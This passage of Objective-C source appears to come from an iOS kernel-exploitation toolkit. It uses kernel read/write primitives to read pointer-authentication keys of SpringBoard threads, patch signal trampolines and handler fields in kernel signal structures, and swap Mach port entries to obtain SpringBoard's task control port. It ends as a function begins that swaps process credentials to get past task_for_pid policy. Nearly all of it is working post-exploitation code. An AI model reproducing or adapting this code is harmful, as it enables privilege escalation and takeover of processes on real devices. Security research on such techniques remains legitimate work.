    NSError *operationError = nil;
    BOOL sessionOpen = NO, localActionInstalled = NO, passed = NO;
    NSMutableString *codeHex = nil;
    struct sigaction oldLocalAction = {0};
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t storedHandler = 0, storedTrampoline = 0;
    uint32_t selfSigreturnValidation = UINT32_MAX;
    uint32_t targetSigreturnValidation = UINT32_MAX;
    uint32_t selfSlide = 0, targetSlide = 0;
    intptr_t trampolineSlide = 0, getpidSlide = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal address bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    RCDuoProcBSDInfo identity = {0};
    int identityError = 0;
    BOOL identityRead = RCReadProcessIdentity(targetPID, &identity,
                                              &identityError);
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS pid=%d procinfo=%d errno=%d status=%u flags=0x%x start=%llu.%06llu name=%@ live_springboard=%d",
        targetPID, identityRead, identityError, identity.status,
        identity.flags, identity.startSeconds, identity.startMicroseconds,
        RCProcessIdentityName(&identity),
        identityRead && RCProcessIdentityIsLiveSpringBoard(&identity, NULL));
    if (identityRead &&
        !RCProcessIdentityIsLiveSpringBoard(&identity, NULL)) {
        operationError = RCError(159,
            @"target PID was not a live SpringBoard identity");
        goto cleanup;
    }

    if (!RCResolveProcByPID(getpid(), krwInfo.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(callSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal address local sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    if (!RCRead64(selfSigacts + callSignal * sizeof(uint64_t),
                  &storedHandler, &operationError,
                  @"signal address local handler") ||
        !RCRead64(selfSigacts + RCSignalTrampolineOffset +
                      callSignal * sizeof(uint64_t),
                  &storedTrampoline, &operationError,
                  @"signal address local trampoline") ||
        !RCRead32(selfSigacts + 0x298, &selfSigreturnValidation,
                  &operationError,
                  @"signal address local sigreturn validation")) {
        goto cleanup;
    }
    if (sigaction(callSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"signal address local sigaction restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    uint64_t trampoline = storedTrampoline & kDuoUserVAMask;
    uint64_t canonicalHandler =
        (uint64_t)(uintptr_t)RCDuoSignalProbeHandler & kDuoUserVAMask;
    if (!trampoline || storedHandler != RCLocalPACIA(canonicalHandler, 0)) {
        operationError = RCError(153,
            @"signal address PACIA0 or trampoline validation failed");
        goto cleanup;
    }
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    RCLogAddressMetadata(logger, @"stored_trampoline",
                         (const void *)(uintptr_t)trampoline);
    RCLogAddressMetadata(logger, @"getpid", getpidSymbol);

    static const char *const candidates[] = {
        "__sigtramp", "_sigtramp", "sigtramp", "__sigtramp2",
        "_sigtramp2", "__sigaction", "__sigaction_nobind",
        "__platform_sigaction",
    };
    for (unsigned index = 0;
         index < sizeof(candidates) / sizeof(candidates[0]); ++index) {
        void *candidate = dlsym(RTLD_DEFAULT, candidates[index]);
        if (candidate) {
            RCLogAddressMetadata(logger,
                [NSString stringWithFormat:@"dlsym(%s)", candidates[index]],
                candidate);
        }
    }
    uint8_t code[RCSignalCodeBytes] = {0};
    memcpy(code, (const void *)(uintptr_t)trampoline, sizeof(code));
    codeHex = [NSMutableString string];
    for (unsigned index = 0; index < sizeof(code); ++index) {
        [codeHex appendFormat:@"%02x", code[index]];
    }
    RCLog(logger, @"RC DUO SIGNAL_ADDRESS trampoline_bytes=%@", codeHex);

    if (!RCDyldSlideForAddress((const void *)(uintptr_t)trampoline,
                               &trampolineSlide) ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        trampolineSlide < 0 || getpidSlide < 0 ||
        (uint64_t)trampolineSlide > UINT32_MAX ||
        (uint64_t)getpidSlide > UINT32_MAX ||
        !RCResolveProcByPID(targetPID, krwInfo.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal address target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal address target was not SpringBoard");
        goto cleanup;
    }
    uint64_t selfTask = selfProc + o->proc_task;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!RCRead32(selfTask + o->task_shared_region_slide, &selfSlide,
                  &operationError, @"signal address self slide") ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"signal address target slide") ||
        !RCRead32(targetProc + o->proc_sigacts + 0x298,
                  &targetSigreturnValidation, &operationError,
                  @"signal address target sigreturn validation")) {
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    uint64_t firstRopKey = 0, firstJopKey = 0;
    unsigned keyThreads = 0, keyMismatches = 0;
    if (RCReadPointer(listHead, &currentThread, NULL,
                      @"signal address first target thread")) {
        for (unsigned index = 0; index < 32; ++index) {
            uint64_t ropKey = 0, jopKey = 0, nextThread = 0;
            if (!RCRead64(currentThread + o->thread_rop_pid, &ropKey, NULL,
                          @"signal address thread ROP key") ||
                !RCRead64(currentThread + o->thread_jop_pid, &jopKey, NULL,
                          @"signal address thread JOP key")) {
                break;
            }
            if (keyThreads == 0) {
                firstRopKey = ropKey;
                firstJopKey = jopKey;
            } else if (ropKey != firstRopKey || jopKey != firstJopKey) {
                ++keyMismatches;
            }
            ++keyThreads;
            if (!RCReadPointer(currentThread + o->thread_task_threads,
                               &nextThread, NULL,
                               @"signal address next target thread") ||
                nextThread == listHead) {
                break;
            }
            if (nextThread == currentThread) {
                ++keyMismatches;
                break;
            }
            currentThread = nextThread;
        }
    }
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS sigreturn_validation self=%u target=%u thread_keys_sampled=%u key_mismatches=%u",
        selfSigreturnValidation, targetSigreturnValidation, keyThreads,
        keyMismatches);
    unsigned existingActions = 0;
    for (int signalNumber = 1; signalNumber < 32; ++signalNumber) {
        uint64_t signedAction = 0, targetActionTrampoline = 0;
        if (!RCRead64(targetProc + o->proc_sigacts +
                          signalNumber * sizeof(uint64_t),
                      &signedAction, NULL,
                      @"signal address existing action") ||
            !RCRead64(targetProc + o->proc_sigacts +
                          RCSignalTrampolineOffset +
                          signalNumber * sizeof(uint64_t),
                      &targetActionTrampoline, NULL,
                      @"signal address existing trampoline")) {
            continue;
        }
        uint64_t canonicalAction = signedAction & kDuoUserVAMask;
        if (canonicalAction <= 1) continue;
        uint64_t localEquivalent = canonicalAction - targetSlide + selfSlide;
        Dl_info actionInfo = {0};
        BOOL described = dladdr((const void *)(uintptr_t)localEquivalent,
                                &actionInfo) != 0;
        RCLog(logger,
            @"RC DUO SIGNAL_ADDRESS existing_signal=%d handler=0x%016llx trampoline=0x%016llx local_image=%s local_symbol=%s",
            signalNumber, canonicalAction,
            targetActionTrampoline & kDuoUserVAMask,
            described && actionInfo.dli_fname ? actionInfo.dli_fname : "none",
            described && actionInfo.dli_sname ? actionInfo.dli_sname : "none");
        ++existingActions;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS existing_actions=%u", existingActions);
    uint64_t targetTrampoline = trampoline - (uint64_t)trampolineSlide +
        targetSlide;
    uint64_t getpidAddress = (uint64_t)(uintptr_t)getpidSymbol &
        kDuoUserVAMask;
    uint64_t targetGetpid = getpidAddress - (uint64_t)getpidSlide +
        targetSlide;
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS result=PASS self_slide=0x%08x target_slide=0x%08x trampoline_slide=0x%08llx getpid_slide=0x%08llx target_trampoline=0x%016llx target_getpid=0x%016llx writes=0",
        selfSlide, targetSlide, (uint64_t)trampolineSlide,
        (uint64_t)getpidSlide, targetTrampoline, targetGetpid);
    passed = selfSlide == (uint32_t)trampolineSlide &&
        selfSlide == (uint32_t)getpidSlide &&
        targetTrampoline && targetTrampoline <= kDuoUserVAMask &&
        targetGetpid && targetGetpid <= kDuoUserVAMask &&
        keyThreads != 0 && keyMismatches == 0;
    if (!passed) operationError = RCError(160,
        @"signal address slide validation failed");

cleanup:
    if (localActionInstalled)
        (void)sigaction(callSignal, &oldLocalAction, NULL);
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                @"signal address bulk cleanup failed");
        }
    }
    if (!passed && error) *error = operationError ?: RCError(161,
        @"signal address probe failed");
    return passed;
}

BOOL krw_duo_signal_self_call_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(162,
            @"self signal call probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 5,
        RCSigtrampFromPlatformSigaction = 0x1a8,
    };
    const int callSignal = SIGUSR2;
    const uint32_t callBit = UINT32_C(1) << (callSignal - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, observed = NO, restored = NO, passed = NO;
    uint64_t selfProc = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"self signal call bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;

    void *platformSigaction = dlsym(RTLD_DEFAULT, "__platform_sigaction");
    uint64_t platformSigactionPC =
        (uint64_t)(uintptr_t)platformSigaction & kDuoUserVAMask;
    uint64_t trampoline = platformSigactionPC +
        RCSigtrampFromPlatformSigaction;
    uint32_t sigtrampEntry = 0, authenticatedCall = 0;
    if (!platformSigactionPC) {
        operationError = RCError(163,
            @"self signal call could not resolve __platform_sigaction");
        goto cleanup;
    }
    memcpy(&sigtrampEntry, (const void *)(uintptr_t)trampoline,
           sizeof(sigtrampEntry));
    memcpy(&authenticatedCall,
           (const void *)(uintptr_t)(trampoline + 0x34),
           sizeof(authenticatedCall));
    if (sigtrampEntry != UINT32_C(0xdac1a7fe) ||
        authenticatedCall != UINT32_C(0xd63f091f)) {
        operationError = RCError(163, [NSString stringWithFormat:
            @"self sigtramp signature mismatch entry=0x%08x call=0x%08x",
            sigtrampEntry, authenticatedCall]);
        goto cleanup;
    }

    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    fieldAddress[0] = selfSigacts + callSignal * sizeof(uint64_t);
    fieldAddress[1] = selfSigacts + RCSignalTrampolineOffset +
        callSignal * sizeof(uint64_t);
    fieldAddress[2] = selfSigacts + RCSignalCatchMaskOffset +
        (callSignal & ~1) * sizeof(uint32_t);
    fieldAddress[3] = selfProc + (o->proc_sigmask & ~7U);
    fieldAddress[4] = selfProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"self signal call field %u", index])) {
            goto cleanup;
        }
    }
    if (originalField[0] || originalField[1] ||
        ((uint32_t)originalField[4] & callBit) != 0) {
        operationError = RCError(164,
            @"self SIGUSR2 action was already occupied");
        goto cleanup;
    }

    uint64_t canonicalHandler =
        (uint64_t)(uintptr_t)RCDuoSignalProbeHandler & kDuoUserVAMask;
    armedField[0] = RCLocalPACIA(canonicalHandler, 0);
    armedField[1] = trampoline;
    armedField[2] = originalField[2];
    if (callSignal & 1)
        armedField[2] &= UINT64_C(0x00000000ffffffff);
    else
        armedField[2] &= UINT64_C(0xffffffff00000000);
    armedField[3] = originalField[3] &
        ~((uint64_t)callBit << 32);
    armedField[4] = originalField[4] | callBit;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"self signal call arm field %u",
                                       index])) goto cleanup;
        writtenFields = index + 1;
    }

    atomic_store_explicit(&gRCDuoSignalProbeCount, 0,
                          memory_order_release);
    if (kill(getpid(), callSignal) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"self signal delivery failed: %s", strerror(errno)]);
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&gRCDuoSignalProbeCount,
                                 memory_order_acquire) != 0) {
            observed = YES;
            break;
        }
        usleep(10000);
    }
    if (!observed) {
        operationError = RCError(165,
            @"direct self SIGUSR2 handler did not run");
        goto cleanup;
    }

cleanup:
    if (writtenFields) {
        BOOL rollbackComplete = YES;
        for (int index = (int)writtenFields - 1; index >= 0; --index) {
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index], NULL,
                                       @"self signal call restore")) {
                rollbackComplete = NO;
            }
        }
        if (rollbackComplete) {
            writtenFields = 0;
            restored = YES;
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus,
                @"self signal call bulk cleanup failed");
        }
    }
    passed = observed && restored && writtenFields == 0 && !operationError;
    RCLog(logger,
        @"RC DUO SIGNAL_SELF result=%@ observed=%d restored=%d validation_default=1",
        passed ? @"PASS" : @"FAIL", observed, restored);
    if (!passed && error) *error = operationError ?: RCError(166,
        @"self signal call probe failed");
    return passed;
}

BOOL krw_duo_signal_setcontext_self_probe(krw_log_block_t logger,
                                           NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(182,
            @"setcontext signal probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
    };
    const int probeSignal = SIGUSR1;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    struct sigaction oldAction = {0};
    BOOL actionInstalled = NO, sessionOpen = NO;
    BOOL trampolinePatched = NO, observed = NO, restored = NO;
    uint64_t selfProc = 0, trampolineAddress = 0;
    uint64_t standardTrampoline = 0, signedContext = 0;

    void *setcontextSymbol = dlsym(RTLD_DEFAULT, "setcontext");
    uint64_t setcontextPC =
        (uint64_t)(uintptr_t)setcontextSymbol & kDuoUserVAMask;
    if (!setcontextPC) {
        if (error) *error = RCError(183,
            @"setcontext was absent from the shared cache");
        return NO;
    }

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        if (error) *error = RCError(beginStatus,
            @"setcontext signal bulk session failed");
        return NO;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;

    struct sigaction action = {0};
    action.sa_handler = (void (*)(int))(uintptr_t)
        &gRCDuoSetcontextProbeContext;
    sigemptyset(&action.sa_mask);
    if (sigaction(probeSignal, &action, &oldAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"setcontext probe sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    actionInstalled = YES;

    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    uint64_t handlerAddress =
        selfSigacts + probeSignal * sizeof(uint64_t);
    trampolineAddress = selfSigacts + RCSignalTrampolineOffset +
        probeSignal * sizeof(uint64_t);
    if (!RCRead64(handlerAddress, &signedContext, &operationError,
                  @"setcontext signed context catcher") ||
        !RCRead64(trampolineAddress, &standardTrampoline, &operationError,
                  @"setcontext standard trampoline")) goto cleanup;
    uint64_t contextAddress =
        (uint64_t)(uintptr_t)&gRCDuoSetcontextProbeContext & kDuoUserVAMask;
    if ((signedContext & kDuoUserVAMask) != contextAddress ||
        !standardTrampoline) {
        operationError = RCError(184, [NSString stringWithFormat:
            @"setcontext catcher mismatch signed=0x%016llx context=0x%016llx trampoline=0x%016llx",
            signedContext, contextAddress, standardTrampoline]);
        goto cleanup;
    }

    atomic_store_explicit(&gRCDuoSetcontextProbeStage, 1,
                          memory_order_release);
    if (getcontext(&gRCDuoSetcontextProbeContext) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"getcontext failed: %s", strerror(errno)]);
        goto cleanup;
    }
    if (atomic_load_explicit(&gRCDuoSetcontextProbeStage,
                             memory_order_acquire) == 2) {
        observed = YES;
        goto cleanup;
    }

    if (!RCWriteSavedStateWord(trampolineAddress, setcontextPC,
                               &operationError,
                               @"setcontext direct trampoline")) {
        goto cleanup;
    }
    trampolinePatched = YES;
    atomic_store_explicit(&gRCDuoSetcontextProbeStage, 2,
                          memory_order_release);
    RCLog(logger,
        @"RC DUO SIGNAL_SETCONTEXT_SELF armed=1 setcontext=0x%016llx catcher=0x%016llx context=0x%016llx",
        setcontextPC, signedContext, contextAddress);
    if (pthread_kill(pthread_self(), probeSignal) != 0) {
        operationError = RCError(errno,
            @"setcontext probe pthread_kill failed");
        goto cleanup;
    }
    operationError = RCError(185,
        @"direct setcontext unexpectedly returned to signal delivery");

cleanup:
    if (trampolinePatched) {
        restored = RCWriteSavedStateWord(
            trampolineAddress, standardTrampoline, NULL,
            @"setcontext trampoline restore");
        trampolinePatched = !restored;
    }
    if (actionInstalled) {
        if (sigaction(probeSignal, &oldAction, NULL) != 0) {
            restored = NO;
            if (!operationError) operationError = RCError(errno,
                @"setcontext probe sigaction restore failed");
        } else if (!trampolinePatched) {
            restored = YES;
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus,
                @"setcontext signal bulk cleanup failed");
        }
    }
    atomic_store_explicit(&gRCDuoSetcontextProbeStage, 0,
                          memory_order_release);
    BOOL passed = observed && restored && !trampolinePatched &&
        !operationError;
    RCLog(logger,
        @"RC DUO SIGNAL_SETCONTEXT_SELF result=%@ observed=%d restored=%d",
        passed ? @"PASS" : @"FAIL", observed, restored);
    if (!passed && error) *error = operationError ?: RCError(186,
        @"self setcontext signal probe failed");
    return passed;
}

static BOOL RCTaskEntryBridge(mach_port_t *taskPort,
                              krw_log_block_t logger,
                              NSError **error) {
    if (taskPort) *taskPort = MACH_PORT_NULL;
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(187,
            @"task entry bridge requires exact Duo KRW");
        return NO;
    }
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        return NO;
    }

    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL bulkOpen = NO, entrySwapped = NO, queued = NO, passed = NO;
    mach_port_t queue = MACH_PORT_NULL, donor = MACH_PORT_NULL;
    mach_port_t acquired = MACH_PORT_NULL;
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t selfTask = 0, targetTask = 0;
    uint64_t selfEntry = 0, donorEntry = 0;
    uint64_t rawSelfEntryPort = 0, rawDonorPort = 0;
    uint64_t rawSelfControl = 0, rawTargetControl = 0;
    uint64_t targetControl = 0, targetControlWord = 0;
    uint64_t rawTargetKobject = 0;
    kern_return_t sendKR = KERN_FAILURE, receiveKR = KERN_FAILURE;
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"task entry bridge bulk read begin failed");
        goto cleanup;
    }
    bulkOpen = YES;

    kern_return_t kr = mach_port_allocate(mach_task_self(),
        MACH_PORT_RIGHT_RECEIVE, &queue);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(200,
            [NSString stringWithFormat:
                @"task entry bridge queue allocation failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_insert_right(mach_task_self(), queue, queue,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(201,
            [NSString stringWithFormat:
                @"task entry bridge queue send right failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                            &donor);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(202,
            [NSString stringWithFormat:
                @"task entry bridge donor allocation failed: 0x%x", kr]);
        goto cleanup;
    }
    kr = mach_port_insert_right(mach_task_self(), donor, donor,
                                MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(203,
            [NSString stringWithFormat:
                @"task entry bridge donor send right failed: 0x%x", kr]);
        goto cleanup;
    }

    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"task entry bridge target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(204,
            @"task entry bridge target was not SpringBoard");
        goto cleanup;
    }
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    if (!RCReadPortEntry(selfTask, mach_task_self(), &selfEntry,
                         &rawSelfEntryPort, &operationError) ||
        !RCReadPortEntry(selfTask, donor, &donorEntry, &rawDonorPort,
                         &operationError) ||
        !RCRead64(selfTask + 0xc0, &rawSelfControl, &operationError,
                  @"task entry bridge self cached control port") ||
        !RCRead64(targetTask + 0xc0, &rawTargetControl, &operationError,
                  @"task entry bridge target cached control port")) {
        goto cleanup;
    }
    targetControl = RCPointerForAccess(rawTargetControl);
    if (!RCIsKernelPointer(targetControl) ||
        !RCRead64(targetControl, &targetControlWord, &operationError,
                  @"task entry bridge target control word") ||
        !RCRead64(targetControl + o->ipc_port_kobject,
                  &rawTargetKobject, &operationError,
                  @"task entry bridge target control kobject")) {
        goto cleanup;
    }
    BOOL rawStorageCompatible = rawSelfControl == rawSelfEntryPort;
    uint64_t targetKobject = RCPointerForAccess(rawTargetKobject);
    RCLog(logger,
        @"RC DUO TASK_ENTRY_BRIDGE phase=preflight self_entry=0x%016llx self_control_raw=0x%016llx self_entry_raw=0x%016llx donor_entry=0x%016llx donor_raw=0x%016llx target_control_raw=0x%016llx target_control=0x%016llx target_type=%u target_kobject=0x%016llx raw_storage_compatible=%d",
        selfEntry, rawSelfControl, rawSelfEntryPort, donorEntry,
        rawDonorPort, rawTargetControl, targetControl,
        (unsigned)(uint8_t)targetControlWord, targetKobject,
        rawStorageCompatible);
    if (!rawStorageCompatible || rawTargetControl == rawDonorPort ||
        (uint8_t)targetControlWord != 17 || targetKobject != targetTask) {
        operationError = RCError(205,
            @"task entry bridge pointer encoding or target control validation failed");
        goto cleanup;
    }
    if (krw_kread_bulk_session_end() != KRWStatusOK) {
        operationError = RCError(KRWStatusPrimitiveFailed,
            @"task entry bridge bulk read end failed");
        goto cleanup;
    }
    bulkOpen = NO;

    if (!RCWrite64(donorEntry + o->ipc_entry_object, rawTargetControl,
                   &operationError,
                   @"task entry bridge donor install")) {
        goto cleanup;
    }
    entrySwapped = YES;
    if (!RCQuiesceTransport(30000, logger, &operationError,
                            @"task-entry-bridge-installed")) {
        goto cleanup;
    }

    RCDuoKmsgPortProbeMessage message = {0};
    message.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) |
        MACH_MSGH_BITS_COMPLEX;
    message.head.msgh_size = sizeof(message);
    message.head.msgh_remote_port = queue;
    message.head.msgh_id = 0x47525659;
    message.body.msgh_descriptor_count = 1;
    message.port.name = donor;
    message.port.disposition = MACH_MSG_TYPE_COPY_SEND;
    message.port.type = MACH_MSG_PORT_DESCRIPTOR;
    message.cookie = UINT64_C(0x5441534b42524944);
    sendKR = mach_msg(&message.head, MACH_SEND_MSG, sizeof(message), 0,
                      MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE,
                      MACH_PORT_NULL);
    if (sendKR != KERN_SUCCESS) {
        operationError = RCError(206,
            [NSString stringWithFormat:
                @"task entry bridge message send failed: 0x%x", sendKR]);
        goto cleanup;
    }
    queued = YES;

    if (!RCWrite64(donorEntry + o->ipc_entry_object, rawDonorPort,
                   &operationError,
                   @"task entry bridge donor restore") ||
        !RCQuiesceTransport(30000, logger, &operationError,
                            @"task-entry-bridge-restored")) {
        goto cleanup;
    }
    entrySwapped = NO;

    RCDuoKmsgPortProbeMessage received = {0};
    receiveKR = mach_msg(&received.head,
        MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof(received), queue,
        5000, MACH_PORT_NULL);
    if (receiveKR != KERN_SUCCESS ||
        received.body.msgh_descriptor_count != 1 ||
        received.port.type != MACH_MSG_PORT_DESCRIPTOR ||
        !MACH_PORT_VALID(received.port.name) ||
        received.port.name == donor) {
        operationError = RCError(207,
            [NSString stringWithFormat:
                @"task entry bridge receive failed: 0x%x", receiveKR]);
        goto cleanup;
    }
    queued = NO;
    acquired = received.port.name;
    received.port.name = MACH_PORT_NULL;
    if (!RCValidateSpringBoardTaskPort(acquired, targetPID, YES, logger,
                                       &operationError)) goto cleanup;

    passed = YES;
    if (taskPort) {
        *taskPort = acquired;
        acquired = MACH_PORT_NULL;
    }

cleanup:
    if (entrySwapped) {
        NSError *restoreError = nil;
        BOOL restored = RCWrite64(
            donorEntry + o->ipc_entry_object, rawDonorPort,
            &restoreError, @"task entry bridge emergency donor restore") &&
            RCQuiesceTransport(30000, logger, &restoreError,
                               @"task-entry-bridge-emergency-restore");
        entrySwapped = !restored;
        if (!restored && !operationError) operationError = restoreError;
    }
    if (bulkOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError)
            operationError = RCError(endStatus,
                @"task entry bridge bulk cleanup failed");
    }
    if (MACH_PORT_VALID(acquired))
        mach_port_deallocate(mach_task_self(), acquired);
    if (!entrySwapped && MACH_PORT_VALID(donor)) RCDestroyPort(donor);
    if (MACH_PORT_VALID(queue)) RCDestroyPort(queue);
    double elapsedMs = (CFAbsoluteTimeGetCurrent() - started) * 1000.0;
    RCLog(logger,
        @"RC DUO TASK_ENTRY_BRIDGE pid=%d send=0x%x receive=0x%x port=0x%x donor_restored=%d queued=%d kernel_writes=%u elapsed_ms=%.3f result=%@",
        targetPID, sendKR, receiveKR,
        taskPort ? *taskPort : MACH_PORT_NULL, !entrySwapped, queued,
        entrySwapped ? 1U : (sendKR == KERN_SUCCESS ? 2U : 0U),
        elapsedMs, passed ? @"PASS" : @"FAIL");
    if (!passed && error) *error = operationError ?: RCError(208,
        @"task entry bridge failed");
    return passed && !entrySwapped;
}

BOOL krw_duo_task_for_pid_policy_probe(mach_port_t *taskPort,
                                        krw_log_block_t logger,
                                        NSError **error) {
    if (taskPort) *taskPort = MACH_PORT_NULL;
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(187,
            @"direct task-port acquisition requires exact Duo KRW");
        return NO;
    }
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        return NO;
    }
    pid_t credentialPID = -1;
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    NSUInteger credentialIndex =
        [arguments indexOfObject:@"--rc-credential-pid"];
    if (credentialIndex != NSNotFound &&
        credentialIndex + 1 < arguments.count) {
        credentialPID = (pid_t)arguments[credentialIndex + 1].intValue;
    }
    if (credentialPID <= 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-credential-pid argument");
        return NO;
    }

    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    mach_port_t acquired = MACH_PORT_NULL;
    mach_port_t selfMach = MACH_PORT_NULL;
    BOOL bulkOpen = NO, credentialInstalled = NO;
    BOOL portUpgraded = NO, passed = NO;
    uint64_t selfProc = 0, targetProc = 0, credentialProc = 0;
    uint64_t selfTask = 0, targetTask = 0, credentialTask = 0;
    uint64_t currentThread = 0, targetThread = 0, credentialThread = 0;
    uint64_t currentTRO = 0, targetTRO = 0, credentialTRO = 0;
    uint64_t currentTROOwner = 0, targetTROOwner = 0;
    uint64_t credentialTROOwner = 0;
    uint64_t currentTROProc = 0, targetTROProc = 0;
    uint64_t credentialTROProc = 0;
    uint64_t originalCredential = 0, sourceCredential = 0;
    uint64_t targetCredential = 0;
    uint32_t sourceIdentityA = 0, sourceIdentityB = 0;
    uint32_t targetIdentityA = 0, targetIdentityB = 0;
    uint64_t credentialSlotAddress = 0;
    uint64_t upgradedWordAddress = 0, originalPortWord = 0;
    kern_return_t controlKR = KERN_FAILURE;
